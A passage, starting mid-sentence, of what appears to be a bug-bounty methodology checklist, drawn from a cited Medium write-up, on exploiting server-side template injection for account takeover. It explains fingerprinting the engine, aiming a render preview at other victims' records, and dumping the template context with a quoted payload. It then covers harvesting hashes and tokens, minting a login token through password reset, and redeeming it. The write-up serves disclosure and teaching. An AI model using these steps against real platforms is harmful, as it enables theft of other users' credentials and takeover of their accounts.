notification wording), read the DEFAULT wording first - engine markers ({% %}, {{ }}, ${}, #set) ship in the defaults and identify the engine for free; (2) after every save, RELOAD AND RE-READ the stored value before concluding anything - a silent 200 that discards input looks identical to saved-and-unrendered; (3) find the RENDER path that previews the template server-side against a chosen record (a ref_id/invoice/customer parameter) - that is the aiming mechanism that turns own-company injection into any-victim data access; (4) on the first successful evaluation, DUMP THE CONTEXT ({{_context|json_encode}} or the engine equivalent) before chasing RCE - list what the template can SEE, then decide where to spend time ('I did it backwards and burned three rounds'); (5) compare the context object against the platform's own API representation of the same entity - fields the API deliberately excludes (password hashes, salts, tokens, internal IDs) that appear in the template context ARE the finding; (6) if a credential field is empty-by-default (login_token), find the public flow that MINTS it (password reset, magic link, invitation) and re-run the read after minting; (7) verify the stolen credential end-to-end by redeeming it in a clean session, and re-run the chain on a second victim account; (8) report the clean-API-vs-raw-row discrepancy as the root cause - the vendor fixed it by sending the same clean object the API already returns; (9) when RCE fails after honest enumeration of the render context, say so and pivot - a proven READ primitive on live credentials beats an unproven EXECUTE primitive, and pays.

> Source: https://medium.com/@HariHax/everyone-chains-ssti-to-rce-i-chained-it-to-account-takeover-c279188ff9ce
